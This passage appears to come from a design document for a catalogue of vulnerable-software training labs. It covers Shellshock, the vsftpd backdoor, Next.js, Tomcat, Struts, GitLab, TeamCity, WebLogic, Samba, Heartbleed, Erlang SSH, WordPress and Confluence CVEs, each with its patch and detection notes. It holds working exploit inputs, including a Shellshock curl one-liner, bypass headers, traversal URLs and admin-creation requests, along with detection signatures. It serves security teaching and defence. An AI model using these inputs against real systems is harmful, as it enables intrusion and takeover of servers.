**Legal.** Jenkins MIT; Vulhub MIT. The godylockz PoC is MIT.

---

### 3.7 `shellshock` — CVE-2014-6271

| | |
|---|---|
| **CVSS / KEV** | 9.8 / KEV 2022-01-28 |
| **Affected** | GNU Bash through 4.3 (and earlier); the fix is Bash 4.3 patch 25+ ([NVD](https://nvd.nist.gov/vuln/detail/CVE-2014-6271)) |
| **Published** | 2014-09-24 |
| **Class** | Bash imports function definitions from environment variables and executes the trailing command (CWE-78) |
| **Target** | `vulhub/bash:4.3.0-with-httpd` (CGI) |
| **Runtime** | Podman rootless, one container, 128 MB |
| **Effort / value** | S / high |

**What the learner sees.** A CGI script passes `User-Agent`, `Referer` or a header into the environment. Bash sees `() { :; }; <command>` and runs the command before the CGI script starts. The lab is a one-request RCE against a 2014 stack, but the lesson is timeless: *the environment is an input channel*, and a shell that parses it is a parser with side effects. The patch changes the function-import parser and adds a prefix check; the lab shows why "sanitize the header" is not the fix.

**Build.** Vulhub's `bash/CVE-2014-6271` image runs Apache with a CGI script; health `/cgi-bin/status`. The patched control is a Debian bookworm `bash` (5.2) with the same CGI script; the exploit fails because the function import rejects the trailing command.

**Exploit.** `curl -H 'User-Agent: () { :;}; /bin/cat /flag' http://target/cgi-bin/status`. The Metasploit module `exploit/multi/http/apache_mod_cgi_bash_env_exec` is BSD-3 and can be the reference, but the one-liner is ours.

**Destruction.** No crash. A shell as `www-data` in the container. The CGI script must not have host mounts.

**Patch and detect.** Patched control: Bash 5.2. Detection: `() {` in headers, `BASH_FUNC_` environment variables, a CGI process spawning `/bin/sh` with a command in its environment, WAF alerts on `() { :;};`. Mitigation: patch Bash; disable CGI.

**Legal.** Bash GPL-3.0; Vulhub MIT; MSF BSD-3.

---

### 3.8 `vsftpd-backdoor` — CVE-2011-2523

| | |
|---|---|
| **CVSS / KEV** | 10.0 (CVSS v2) / not in KEV |
| **Affected** | vsftpd 2.3.4 downloaded between 2011-06-30 and 2011-07-03; the backdoor opens a shell on TCP/6200 ([Ubuntu CVE](https://ubuntu.com/security/CVE-2011-2523)) |
| **Published** | 2011-07-04 |
| **Class** | Supply-chain backdoor in the source tarball (CWE-506) |
| **Target** | Build `vsftpd-2.3.4-infected` from source in a `debian:bookworm-slim` image |
| **Runtime** | Podman rootless, one container, 64 MB |
| **Effort / value** | S–M / medium |

**What the learner sees.** A username containing `:)` triggers a hidden `execve("/bin/sh")` on port 6200. The lesson is *the build artifact is part of the attack surface*: the source looked like vsftpd, the version string was right, and the tarball was modified. The patch is not a code fix; it is "use the clean tarball and verify the hash". That is the supply-chain lesson, and it pairs well with a later xz-utils discussion (which is rejected as a lab because it is not exploitable post-build).

**Build.** The infected source is mirrored in [nikdubois/vsftpd-2.3.4-infected](https://github.com/nikdubois/vsftpd-2.3.4-infected); build it with `make` in a Debian image. A 2011 source tree can fail on a modern glibc/OpenSSL; if it does, pin an older Debian base or use the prebuilt Metasploitable2 target. The clean control is the same build from the official 2.3.4 tarball (or 2.3.5) with a different hash. The container runs `vsftpd` in the foreground; health is a TCP connect to 21.

**Exploit.** Connect to 21, send `USER x:)`, `PASS x`, then connect to 6200 and run `id`. The Metasploit module `exploit/unix/ftp/vsftpd_234_backdoor` is BSD-3; the Nmap NSE script `ftp-vsftpd-backdoor` (NPSL) can be invoked as an external tool, not bundled.

**Destruction.** No crash. A root shell in the container. The backdoor binds 6200; publish it only on loopback if the lab UI needs it, otherwise keep it inside the lab network.

**Patch and detect.** Patched control: clean vsftpd 2.3.4/2.3.5; the `:)` trigger does nothing and 6200 is closed. Detection: a listener on 6200, `vsftpd` spawning `/bin/sh`, the `:)` string in FTP usernames, a tarball hash mismatch. The patch walkthrough is a hash comparison and a rebuild, which is the point.

**Legal.** vsftpd GPL-2.0; the infected mirror is a historical artifact; the clean source is GPL-2.0. MSF BSD-3.

---

## 4. Tier 2 — the next twelve

Tier 2 labs are still one-click, but each has one complicating factor: a heavy image, a proprietary component, a cluster, or an exploit that needs calibration. They cover the classes Tier 1 does not: authorization bypass, path equivalence, OGNL, deserialization, NTLM/SSRF (later), and protocol-level memory disclosure.

### 4.1 `nextjs-middleware` — CVE-2025-29927

| | |
|---|---|
| **CVSS / KEV** | 9.1 / not in KEV (2026.12.11) |
| **Affected** | Next.js 11.1.4 through 12.3.4, 13.x through 13.5.8, 14.x through 14.2.24, 15.x through 15.2.2; fixed 12.3.5, 13.5.9, 14.2.25, 15.2.3 ([GHSA-f82v-jwr5-mffw](https://github.com/vercel/next.js/security/advisories/GHSA-f82v-jwr5-mffw)) |
| **Published** | 2025-03-21 |
| **Class** | Middleware authorization bypass via the internal `x-middleware-subrequest` header (CWE-285) |
| **Target** | `vulhub/nextjs:15.2.2` |
| **Runtime** | Podman rootless, one container, 256 MB |
| **Effort / value** | S / high |

**What the learner sees.** Next.js uses a header to prevent recursive middleware execution. If a client sends it, the server believes the request already passed through middleware and skips the auth check. The lab has a `/admin` route protected only by `middleware.ts`; the baseline is a 307 to `/login`, the exploit is a 200 with the admin page. The lesson is *never put the only authorization check in a layer the client can convince the server to skip*. The patch strips the header from external requests and adds a build-time constant.

**Build.** Vulhub image, port 3000, a tiny app with a protected route and a cookie. Patched control: 15.2.3.

**Exploit.** A single GET with `x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware`. The MSF module `auxiliary/scanner/http/nextjs_middleware_auth_bypass` is BSD-3. Many PoCs exist; the header is the whole exploit, so write it ourselves.

**Destruction.** None. Read-only access to the admin page; no state change. This is a good first "safe" lab for a beginner.

**Patch and detect.** Patched control: 15.2.3. Detection: the header in access logs, a 200 to a protected route without a session, `middleware` skipped in traces. Mitigation: upgrade; at the edge, strip `x-middleware-subrequest`.

**Legal.** Next.js MIT; Vulhub MIT; MSF BSD-3.

---

### 4.2 `tomcat-partial-put` — CVE-2025-24813

| | |
|---|---|
| **CVSS / KEV** | 9.8 / KEV 2025-04-01 |
| **Affected** | Tomcat 11.0.0-M1–11.0.2, 10.1.0-M1–10.1.34, 9.0.0.M1–9.0.98, 8.5.0–8.5.100; fixed 11.0.3, 10.1.35, 9.0.99 ([Tomcat advisory](https://tomcat.apache.org/security-9.html)) |
| **Published** | 2025-03-10 |
| **Class** | Partial PUT stages a temp file whose name is path-equivalent to a session file; a deserialized session gives RCE (CWE-22, CWE-502) |
| **Target** | `vulhub/tomcat:9.0.97` with a writable DefaultServlet and `PersistentManager` |
| **Runtime** | Podman rootless, one container, 512 MB |
| **Effort / value** | M / high |

**What the learner sees.** Tomcat accepts `PUT` with `Content-Range` and writes the partial body to a temp file named after the request path, with `/` replaced by `.`. An attacker uploads a serialized session to a name that maps to `SESSIONS.ser`; Tomcat deserializes it on restart or session load. The lab teaches *path equivalence* (the same file, two names), *temp-file staging*, and *deserialization sinks*. The patch uses a random temp name and validates the path.

**Build.** Vulhub image; the README configures `readonly=false` and `PersistentManager`. Health `/`. The patched control is 9.0.99. The exploit needs a gadget chain; [ysoserial](https://github.com/frohoff/ysoserial) (MIT) generates it, or use the MSF module `exploit/multi/http/tomcat_partial_put_deserialization` (BSD-3).

**Destruction.** RCE in the container; a deserialization failure can crash the JVM. Limits: 1 CPU, 512 MB, 5-minute run. The session file is in the container's `work/` directory; reset removes it.

**Patch and detect.** Patched control: 9.0.99. Detection: `PUT` with `Content-Range`, a `*.session` file in `work/Catalina`, `ObjectInputStream` reading a file under the temp dir, a JVM restart after an upload. Mitigation: disable write on the DefaultServlet, disable session persistence.

**Legal.** Tomcat Apache-2.0; Vulhub MIT; ysoserial MIT; MSF BSD-3.

---

### 4.3 `struts2-s2-045` — CVE-2017-5638

| | |
|---|---|
| **CVSS / KEV** | 9.8 / KEV 2021-11-03 |
| **Affected** | Struts 2.3.5–2.3.31 and 2.5–2.5.10; fixed 2.3.32 / 2.5.10.1 ([NVD](https://nvd.nist.gov/vuln/detail/CVE-2017-5638)) |
| **Published** | 2017-03-11 |
| **Class** | OGNL injection in the Jakarta multipart parser's exception message (CWE-917) |
| **Target** | `vulhub/struts2:2.3.30` (showcase app) |
| **Runtime** | Podman rootless, one container, 512 MB |
| **Effort / value** | S / high |

**What the learner sees.** A malformed `Content-Type` header causes an exception; the exception message is evaluated as OGNL. The attacker puts `%{(#cmd='id').(#iswin=…).(#cmds={…})…}` in the header and gets command output. The lesson is *expression languages are code*, and *error paths are reachable*. The patch disables OGNL evaluation of the exception message and hardens the multipart parser.

**Build.** Vulhub image, port 8080, health `/struts2-showcase/`. Patched control: a Struts 2.5.33 showcase build, or the same app with the OGNL sandbox; the lab can use the vendor's fixed WAR.

**Exploit.** One `curl` with the Content-Type payload; the MSF module `exploit/multi/http/struts2_content_type_ognl` is BSD-3 and is the reference. The payload is long but well documented; we can ship our own annotated version.

**Destruction.** RCE in the container. No crash expected. The showcase app has many endpoints; the lab should expose only the vulnerable upload page.

**Patch and detect.** Patched control: 2.5.33. Detection: `Content-Type` containing `%{`, OGNL markers (`#_memberAccess`, `ProcessBuilder`), a `java.lang.ProcessBuilder` in the logs. Mitigation: upgrade; a WAF rule on `%{` in Content-Type is a stopgap.

**Legal.** Struts Apache-2.0; Vulhub MIT; MSF BSD-3.

---

### 4.4 `ofbiz-auth-bypass` — CVE-2023-51467

| | |
|---|---|
| **CVSS / KEV** | 9.8 / not in KEV (mass-exploited in early 2024) |
| **Affected** | Apache OFBiz < 18.12.11; fixed 18.12.11 ([Apache advisory](https://lists.apache.org/thread/9tmf9qyyhgh6m052rhz7lg9vxn390bdv)) |
| **Published** | 2023-12-26 |
| **Class** | Auth bypass via `requirePasswordChange=Y` → SSRF / Groovy execution (CWE-287) |
| **Target** | `vulhub/ofbiz:18.12.10` |
| **Runtime** | Podman rootless, one container, 1 GB |
| **Effort / value** | S / high |

**What the learner sees.** The login flow checks `requirePasswordChange` in a way that can be satisfied by a request parameter, so the `ProgramExport` endpoint is reachable without a session. A Groovy script runs. The lesson is *authentication state in a parameter*, and *the shortest path from an auth bypass to RCE is an admin feature that executes code*. The patch makes the check server-side and removes the parameter path.

**Build.** Vulhub image, port 8443 (HTTPS, self-signed) or 8080; health `/webtools/control/main`. Patched control: 18.12.11.

**Exploit.** `POST /webtools/control/ProgramExport?requirePasswordChange=Y` with a Groovy payload; the MSF module `exploit/linux/http/apache_ofbiz_deserialization` is adjacent (CVE-2023-49070), while the Nuclei template `CVE-2023-51467` is the read-only check. Write the Groovy request ourselves; it is short.

**Destruction.** RCE in the container. OFBiz is Java and memory-hungry; 1 GB is the floor. The Groovy payload can write files in the container; reset removes them.

**Patch and detect.** Patched control: 18.12.11. Detection: `requirePasswordChange` in requests, `/webtools/control/ProgramExport` from an unauthenticated IP, Groovy class loading, a new `.groovy` file in the container. Mitigation: upgrade; block `ProgramExport` at the proxy.

**Legal.** OFBiz Apache-2.0; Vulhub MIT.

---

### 4.5 `gitlab-file-read` — CVE-2026-85706

| | |
|---|---|
| **CVSS / KEV** | 10.0 / KEV 2026-09-12 |
| **Affected** | GitLab CE/EE 18.7–18.11.11, 19.0–19.0.8, 19.1–19.1.7, 19.2–19.2.5, 19.3–19.3.1; fixed 18.11.12, 19.0.9, 19.1.8, 19.2.6, 19.3.2 ([GitLab patch release](https://docs.gitlab.com/releases/patches/patch-release-gitlab-19-3-2-released/)) |
| **Published** | 2026-09-12 |
| **Class** | Workhorse/Rails path-confusion: Rails reads a request-supplied local path before project resolution/authentication; a reflected Rack parse error discloses the bytes (CWE-22) |
| **Target** | `vulhub/gitlab:19.3.1` (Omnibus, PostgreSQL, Redis) |
| **Runtime** | Podman rootless, 4 CPU, 6 GB, 10 GB disk; first boot 5–10 minutes |
| **Effort / value** | L / high |

**What the learner sees.** A single unauthenticated request to the Repository Files/Commits API with a percent-encoded `files` segment bypasses Workhorse's upload handling. Rails opens `file.path` before it checks the project or the user. The response is usually a 400, but the error reflects file bytes when the file contains a `%`-escape that breaks Rack's parser. The lab reads `gitlab.yml` (which contains such bytes) and shows the difference between "the file was opened" and "the file was disclosed". The lesson is *authorization must precede I/O*, and *error messages are an exfiltration channel*.

**Build.** Vulhub's `gitlab/CVE-2026-85706` compose; the README includes `poc.py` (MIT). The image is 1.4 GB; 4 GB RAM is the minimum and 6 GB is the recommended cap; first boot takes several minutes. Health: `/users/sign_in` returns 200. Patched control: 19.3.2.

**Exploit.** `python3 poc.py http://target:8080` reads `gitlab.yml`; `-f` selects another file. The MSF module `auxiliary/gather/gitlab_file_read_cve_2026_85706` is BSD-3. The PoC's license is Vulhub MIT, so it can be vendored with attribution.

**Destruction.** No crash. It is a read-only bug; the lab must not target real GitLab data. The container's `gitlab.yml` is generated at boot, so no secrets are needed. Resource limits are the main risk: without a 6 GB cap the Omnibus container can pressure the host.

**Patch and detect.** Patched control: 19.3.2. Detection: requests with `%66iles` or mixed-encoding API paths, 400 responses containing file fragments, Workhorse `written_bytes` anomalies, unauthenticated API reads. Mitigation: upgrade; put GitLab behind an authenticating proxy.

**Legal.** GitLab is MIT for CE (EE is proprietary); the Vulhub image contains the open-source CE. Vulhub MIT; MSF BSD-3.

---

### 4.6 `teamcity-bypass` — CVE-2024-27198

| | |
|---|---|
| **CVSS / KEV** | 9.8 / KEV 2024-03-07 |
| **Affected** | TeamCity On-Premises < 2023.11.4 ([JetBrains advisory](https://blog.jetbrains.com/teamcity/2024/03/additional-critical-security-issues-affecting-teamcity-on-premises-cve-2024-27198-and-cve-2024-27199-update-to-2023-11-4-now/)) |
| **Published** | 2024-03-04 |
| **Class** | Alternate-path authentication bypass (`?jsp=…;.jsp`) → admin actions (CWE-288) |
| **Target** | `vulhub/teamcity:2023.11.3` |
| **Runtime** | Podman rootless, 2 CPU, 4 GB |
| **Effort / value** | M / high |

**What the learner sees.** The TeamCity JSP dispatcher accepts a path parameter that ends in `;.jsp`; the auth filter treats it as a static resource while the servlet dispatches to an admin endpoint. The lab uses the read-only `/app/rest/server` proof, then creates an admin token and runs a build step. The lesson is *path normalization and filter ordering*, and *CI servers are credential vaults*. The patch fixes the dispatcher and the filter.

**Build.** Vulhub image, port 8111, health `/login.html`. TeamCity starts in evaluation mode; no license key is needed for a fresh container, but the UI will show an expiry warning. Reset the container after 30 days or accept the warning. Patched control: 2023.11.4.

**Exploit.** `GET /hax?jsp=/app/rest/server;.jsp` returns XML with `internalId` while the baseline `/app/rest/server` is 401. The MSF module `exploit/multi/http/jetbrains_teamcity_rce_cve_2024_27198` is BSD-3 and performs the full admin/token/RCE chain. The lab can stop at the read-only proof and add the RCE as an optional destructive step.

**Destruction.** Creating an admin token and running a build step modifies the target. It is contained; reset recreates the container. TeamCity is JVM-heavy; 4 GB is the floor for a comfortable UI.

**Patch and detect.** Patched control: 2023.11.4. Detection: `;.jsp` in request paths, 200s to `/app/rest/server` without a token, new admin users/tokens, build steps that run shell commands. Mitigation: upgrade; restrict the server port.

**Legal.** TeamCity is proprietary; the Docker image is distributed for evaluation. Do not redistribute the image. Vulhub MIT (compose); MSF BSD-3.

---

### 4.7 `weblogic-console` — CVE-2020-14882

| | |
|---|---|
| **CVSS / KEV** | 9.8 / KEV 2021-11-03 |
| **Affected** | WebLogic 10.3.6.0, 12.1.3.0, 12.2.1.3.0, 12.2.1.4.0; fixed in the October 2020 CPU ([Oracle advisory](https://www.oracle.com/security-alerts/cpuoct2020.html)) |
| **Published** | 2020-10-20 |
| **Class** | Path traversal in the console servlet bypasses auth; the console then deploys a WAR (CWE-22, CWE-306) |
| **Target** | `vulhub/weblogic:12.2.1.3` (644 MB compressed, ~2 GB on disk) |
| **Runtime** | Podman rootless, 2 CPU, 2 GB |
| **Effort / value** | M / high |

**What the learner sees.** `GET /console/css/%252e%252e%252fconsole.portal` reaches the admin console without a session. The console's deployment feature installs a WAR, which gives a shell. The lesson is *double URL decoding*, *path traversal in a servlet*, and *an admin console is an RCE feature*. The patch adds a path check and a session check.

**Build.** Vulhub image; startup ~60–90 seconds; health `/console/login/LoginForm.jsp`. Patched control: the same domain with the January 2021 CPU, or a build from the patched installer. The image is proprietary; do not redistribute.

**Exploit.** The traversal URL is public; the MSF module `exploit/multi/http/weblogic_admin_handle_rce` is BSD-3. The lab can use a benign WAR that writes a marker file, or the full MSF payload for the destructive variant.

**Destruction.** WAR deployment modifies the domain; a shell is possible. 2 GB memory; a JVM OOM can take the container down, not the host. Reset recreates the domain.

**Patch and detect.** Patched control: October 2020 CPU. Detection: `%252e%252e` in `/console/css/`, 200s to `console.portal` without a session, new deployments in the domain logs. Mitigation: upgrade; block the console from untrusted networks.

**Legal.** WebLogic is proprietary Oracle software; the Vulhub image is for local testing only. Do not redistribute.

---

### 4.8 `sambacry` — CVE-2017-7494

| | |
|---|---|
| **CVSS / KEV** | 9.8 / KEV 2023-03-30 |
| **Affected** | Samba 3.5.0 through 4.6.3 (and 4.5.x/4.4.x before the fixes); fixed 4.6.4, 4.5.10, 4.4.14 ([Samba advisory](https://www.samba.org/samba/security/CVE-2017-7494.html)) |
| **Published** | 2017-05-30 (disclosed 2017-05-24) |
| **Class** | A writable share accepts a `.so`; the server loads it as a module (CWE-94) |
| **Target** | `vulhub/samba:4.6.3` |
| **Runtime** | Podman rootless, one container, 256 MB |
| **Effort / value** | S / high |

**What the learner sees.** Samba exposes a writable share. The attacker uploads a shared object and asks the server to load it via a crafted RPC path. The lesson is *file upload + module loading = code execution*, and *the SMB stack is a network service with a long memory*. The patch restricts module loading to the configured `modules` directory.

**Build.** Vulhub image, ports 445/139, health `smbclient -L`. Patched control: 4.6.4. The exploit needs a Linux `.so` built for the target's libc; include the source and a build step.

**Exploit.** MSF `exploit/linux/samba/is_known_pipename` is BSD-3; the payload is a reverse shell or a `touch /tmp/pwned` command. Reimplementing the RPC is unnecessary; use MSF or a small Python [Impacket](https://github.com/fortra/impacket) client (Impacket uses a modified Apache license; check its LICENSE before vendoring).

**Destruction.** RCE as the Samba user (often root in the container). No crash expected. Port 445 inside the lab only; never publish SMB on the host.

**Patch and detect.** Patched control: 4.6.4. Detection: a new `.so` in a writable share, `smbd` loading a module from a share path, `is_known_pipename` RPC traffic, a shell spawned by `smbd`. Mitigation: upgrade; `nt pipe support = no`; mount shares `noexec`.

**Legal.** Samba GPL-3.0; Vulhub MIT; MSF BSD-3; Impacket modified Apache license.

---

### 4.9 `heartbleed` — CVE-2014-0160

| | |
|---|---|
| **CVSS / KEV** | 7.5 / KEV 2022-05-04 |
| **Affected** | OpenSSL 1.0.1 through 1.0.1f; fixed 1.0.1g ([Heartbleed](https://heartbleed.com/)) |
| **Published** | 2014-04-07 |
| **Class** | TLS heartbeat request with a forged length returns adjacent process memory (CWE-125) |
| **Target** | `vulhub/openssl:1.0.1c-with-nginx` |
| **Runtime** | Podman rootless, one container, 128 MB |
| **Effort / value** | S / high |

**What the learner sees.** The heartbeat extension trusts the client's payload length. A 1-byte payload with a 64 KB declared length returns 64 KB of memory, including keys and session data. The lesson is *length fields are a trust boundary*, and *a read-only bug can be worse than a crash*. The patch bounds-checks the payload before copying.

**Build.** Vulhub image, port 443, health `openssl s_client -connect`. Patched control: OpenSSL 1.0.1g or a modern `nginx:alpine` with TLS 1.3; the heartbeat extension is disabled.

**Exploit.** A ~60-line Python heartbeat client, or the Nmap `ssl-heartbleed` script (invoke as an external tool; NPSL is not GPL-compatible for bundling). `sensepost/heartbleed-poc` has no license; reference only. The lab reads a decoy "private key" placed in the process memory; never a real key.

**Destruction.** No crash; the server keeps serving. The leak can include other tenants' data in a shared process, which is the point. The lab container has a single tenant.

**Patch and detect.** Patched control: 1.0.1g. Detection: heartbeat requests with a payload length that does not match the record, `ssl-heartbleed` alerts, a TLS server with the heartbeat extension enabled (post-patch it should be off), memory dumps containing PEM markers. Mitigation: upgrade; disable heartbeats.

**Legal.** OpenSSL Apache-2.0 (1.0.1 was OpenSSL/SSLeay license); Vulhub MIT.

---

### 4.10 `erlang-ssh` — CVE-2025-32433

| | |
|---|---|
| **CVSS / KEV** | 10.0 / KEV 2025-06-09 |
| **Affected** | Erlang/OTP < 27.3.3, < 26.2.5.11, < 25.3.2.20 ([Erlang advisory](https://github.com/erlang/otp/security/advisories/GHSA-37cp-fgue-ghfv)) |
| **Published** | 2025-04-16 |
| **Class** | SSH channel request processed before authentication; `ssh_connection` handler runs a command (CWE-287, CWE-306) |
| **Target** | `erlang:27.3.2` + a 20-line SSH daemon |
| **Runtime** | Podman rootless, one container, 256 MB |
| **Effort / value** | S / high |

**What the learner sees.** The Erlang SSH server accepts `SSH_MSG_CHANNEL_REQUEST` before the user authenticates. The request opens a channel and runs `exec`; the server's state machine does not check the auth flag. The lesson is *protocol state machines must enforce order*, and *a pre-auth RCE can be a missing `if`*. The patch rejects channel requests before auth.

**Build.** `erlang:27.3.2`, `ssh:daemon(2222, [{system_dir, ...}, {user_dir, ...}])`, a host key generated at build time. Health: a TCP connect to 2222. Patched control: OTP 27.3.3.

**Exploit.** A raw SSH handshake with a `SSH_MSG_CHANNEL_OPEN` and `SSH_MSG_CHANNEL_REQUEST` before `SSH_MSG_USERAUTH_REQUEST`. Public PoCs exist (many unlicensed); the MSF module `exploit/linux/ssh/ssh_erlangotp_rce` is BSD-3 and is the reference. The lab can use a small Python/Paramiko variant; Paramiko is LGPL-2.1 (GPL-compatible? LGPL-2.1 allows linking; check).

**Destruction.** RCE as the Erlang user; no crash. The SSH daemon is the only service; 256 MB is enough.

**Patch and detect.** Patched control: OTP 27.3.3. Detection: channel requests before userauth, `ssh_connection` events with no authenticated user, a shell spawned by `sshd`/`beam.smp`. Mitigation: upgrade; restrict SSH to trusted networks.

**Legal.** Erlang/OTP Apache-2.0; MSF BSD-3; Paramiko LGPL-2.1.

---

### 4.11 `wordpress-wp2shell` — CVE-2026-63030 / CVE-2026-60137

| | |
|---|---|
| **CVSS / KEV** | 9.8 / not in KEV (2026.12.11) |
| **Affected** | WordPress 6.9.0–6.9.4 and 7.0.0–7.0.1 (route confusion); SQLi additionally 6.8.0–6.8.5. Fixed 6.8.6, 6.9.5, 7.0.2 ([Vulhub README](https://github.com/vulhub/vulhub/tree/master/wordpress/CVE-2026-63030)) |
| **Published** | 2026-07-17 |
| **Class** | REST batch route confusion + `author__not_in` SQL injection → admin creation (CWE-436, CWE-89) |
| **Target** | `vulhub/wordpress:6.9.4` + MySQL 8.0 |
| **Runtime** | Podman rootless, 1 CPU, 1 GB |
| **Effort / value** | S–M / high |

**What the learner sees.** A nested REST batch request misaligns `$matches` and `$validation`, so a later sub-request is dispatched with another route's handler. The `author_exclude` parameter survives validation on the categories endpoint and reaches `WP_Query`'s `author__not_in`, which interpolates a string. Blind SQLi creates an admin. The lesson is *request batching creates confused-deputy bugs*, and *a CMS's REST API is a large attack surface*. The patch fixes the array alignment and the SQLi.

**Build.** Vulhub compose; the image auto-installs WordPress with `admin/admin` and a Hello World post. Health `/wp-login.php`. Patched control: 6.9.5. The MySQL container needs ~30 seconds; poll the WordPress installer, don't sleep.

**Exploit.** Vulhub's `poc.py` (MIT) performs the chain and stops at admin creation; it is a good annotated reference. The MSF module `auxiliary/scanner/http/wordpress_wp2shell_sqli` is BSD-3 for the SQLi check. The lab's end state is a new admin, not a plugin install; keep it read/write-minimal.

**Destruction.** Creates a user and writes to the database; no crash. Reset must recreate the database volume, not just the web container. 1 GB is enough for WordPress + MySQL; 2 GB is comfortable.

**Patch and detect.** Patched control: 6.9.5. Detection: nested `/wp/v2/batch` requests with mismatched routes, `author_exclude` strings containing SQL, new admin users, `oembed_cache` posts created in a burst. Mitigation: upgrade; disable the batch endpoint if unused; a WAF rule on nested batch requests.

**Legal.** WordPress GPL-2.0-or-later; Vulhub MIT; MySQL GPL-2.0 (with FOSS exception). Fine for a lab.

---

### 4.12 `tomcat-tribes` — CVE-2026-34486

| | |
|---|---|
| **CVSS / KEV** | 7.5 (third-party scoring; Apache rates it Important) / KEV 2026-08-04 |
| **Affected** | Tomcat 11.0.20, 10.1.53, 9.0.116 only (regression introduced by the CVE-2026-29146 fix); fixed 11.0.21, 10.1.54, 9.0.117 ([Tomcat advisory](https://tomcat.apache.org/security-11.html)) |
| **Published** | 2026-04-09 |
| **Class** | `EncryptInterceptor` catches decryption failures and forwards the plaintext to the deserialization sink (CWE-311/CWE-502) |
| **Target** | `vulhub/tomcat:9.0.116` with a Tribes cluster receiver on 4000 |
| **Runtime** | Podman rootless, 1 container (or 2 for a real cluster), 1 GB |
| **Effort / value** | M / high |

**What the learner sees.** Tribes is Tomcat's cluster messaging. `EncryptInterceptor` is supposed to encrypt and authenticate messages. A regression in the fix for a padding oracle catches `GeneralSecurityException` but does not rethrow, so an unencrypted message reaches the Java deserialization sink. The lesson is *fail-open error handling*, and *a security fix can introduce a worse bug*. The patch rethrows and rejects the message.

**Build.** Vulhub's `tomcat/CVE-2026-34486` compose; the README has the cluster config. Health: HTTP 8080; the Tribes receiver 4000 is internal. Patched control: 9.0.117.

**Exploit.** A serialized `CommonsCollections6` payload sent unencrypted to port 4000; `ysoserial` (MIT) generates it. Public PoCs: [striga-ai/CVE-2026-34486](https://github.com/striga-ai/CVE-2026-34486) and [Jonathan1010/CVE-2026-34486](https://github.com/Jonathan1010/CVE-2026-34486), both **no license** — reference only. Write our own sender and annotate the fail-open path.

**Destruction.** RCE in the Tomcat JVM; a bad payload can crash it. The receiver port must stay inside the lab network. Limits 1 CPU/1 GB; a deserialization crash is acceptable.

**Patch and detect.** Patched control: 9.0.117. Detection: plaintext Tribes messages on 4000, `EncryptInterceptor` exceptions followed by a deserialization, `ObjectInputStream` on cluster traffic. Mitigation: upgrade; use TLS-PSK (Tomcat 11.0.30+ fixed a related TLS-PSK issue), or disable the cluster receiver.

**Legal.** Tomcat Apache-2.0; Vulhub MIT; ysoserial MIT.

---

## 5. Tier 3 — advanced, proprietary, or resource-heavy

Tier 3 is not "worse". It is "the app should not promise one-click". Some of these are the most educational labs in the catalog; they need a license acknowledgement, a big image, a VM, or a host helper.

### 5.1 Web and enterprise

#### `confluence-admin` — CVE-2023-22515

- **CVSS / KEV:** 9.8 (v3.1) / 10.0 (v3.0) / KEV 2023-10-05.
- **Affected / published:** Confluence Data Center and Server 8.0.0–8.5.1; fixed 8.5.2; published 2023-10-04.
- **Class:** Broken access control via attribute overwrite; the setup wizard is re-enabled and an admin is created (CWE-284).
- **Lesson:** a setup endpoint that can be re-enabled is a permanent installation backdoor.
- **Target:** `vulhub/confluence:8.5.1` + PostgreSQL 15; **requires an Atlassian trial license** entered in the setup wizard. That license gate is why this is Tier 3, not Tier 2.
- **Exploit:** `GET /server-info.action?bootstrapStatusProvider.applicationConfig.setupComplete=false`, then `POST /setup/setupadministrator.action` with a new admin. MSF `exploit/multi/http/atlassian_confluence_rce_cve_2023_22515` (BSD-3) automates it; the lab should create the admin and stop.
- **Blast radius:** creates an admin; no crash. 3 GB RAM, 2–4 minutes startup.
- **Patch / detect:** 8.5.2; detection is a `setupComplete=false` request, a second setup wizard after installation, a new admin. Mitigation: restrict `/setup/*` and `/server-info.action` after install.
- **Legal:** Confluence is proprietary; the image is for local evaluation only. Do not redistribute. User must accept the Atlassian trial terms.

#### `confluence-ognl` — CVE-2023-22527

- **CVSS / KEV:** 9.8 / 10.0 / KEV 2024-01-24.
- **Affected / published:** Confluence 8.0.x–8.5.3; fixed 8.5.4; published 2024-01-16.
- **Class:** OGNL template injection in a velocity template (CWE-917).
- **Lesson:** a template engine reachable from a request is a code engine; the fix is the sandbox, not a blocklist.
- **Target:** `vulhub/confluence:8.5.3`; same license gate.
- **Exploit:** a single POST to a template endpoint with an OGNL payload; MSF `atlassian_confluence_rce_cve_2023_22527`. The 2022-26134 and 2021-26084 OGNL bugs are the warm-ups (Vulhub has both).
- **Blast radius:** RCE in the Confluence JVM. 3 GB.
- **Patch / detect:** 8.5.4; OGNL markers in requests, `ProcessBuilder` in logs.
- **Legal:** as above.

#### `axis-confluence` — CVE-2026-90436

- **CVSS / KEV:** 9.8 / KEV 2026-11-18.
- **Affected / published:** Apache Axis 1.x through 1.4, as bundled in Confluence Data Center 1.x–9.x when the Remote API (XML-RPC & SOAP) is enabled. Atlassian lists 9.2.28 as fixed; check the advisory for the 9.3+ branches. Published 2026-11-06 (the CVE is "unsupported when assigned" because Axis 1 is EOL).
- **Class:** A SOAP `<Fault>` with `<detail><exceptionName>` makes Axis load and instantiate an attacker-named class before the `AxisFault` check and before SOAP token auth. A class on the classpath with a useful static initializer/String constructor gives RCE (CWE-502).
- **Lesson:** deserialization in an EOL dependency is still reachable through a supported product.
- **Target:** `atlassian/confluence:9.2.27` + PostgreSQL 15, evaluation license, Remote API enabled in General Configuration. Health: `/plugins/servlet/soap-axis1/confluenceservice-v2` returns the Axis service page; a 403 means the feature is off.
- **Exploit:** MSF `exploit/multi/http/atlassian_confluence_rce_cve_2026_90436` (BSD-3) sends the fault, then points the loaded Spring class at an XML application context served by the lab. The callback is HTTP inside the lab network; the module supports SSL to Confluence and a separate `SRVSSL` for the callback.
- **Blast radius:** RCE in the Confluence JVM; no crash expected. 3 GB RAM. The callback container is the only outbound path.
- **Patch / detect:** 9.2.28, or disable the Remote API. Detection: SOAP faults with `exceptionName` to `/plugins/servlet/soap-axis1/`, a `ProcessBuilder`/Spring context load, outbound HTTP from Confluence to an unknown host, a new `/tmp` executable.
- **Value:** high: a current KEV entry that teaches "EOL dependency inside a supported product", and the lab fits the existing Confluence image plus one callback.
- **Legal:** Confluence proprietary, Axis Apache-2.0 but EOL; local evaluation only.

#### `gitlab-exiftool` — CVE-2021-22205

- **CVSS / KEV:** 10.0 / KEV 2021-11-03.
- **Affected / published:** GitLab CE/EE 11.9–13.10.2; fixed 13.10.3; published 2021-04-23.
- **Class:** ExifTool parses a DjVu file and evaluates a Perl expression (CWE-94).
- **Lesson:** every file parser in the upload path is part of the attack surface.
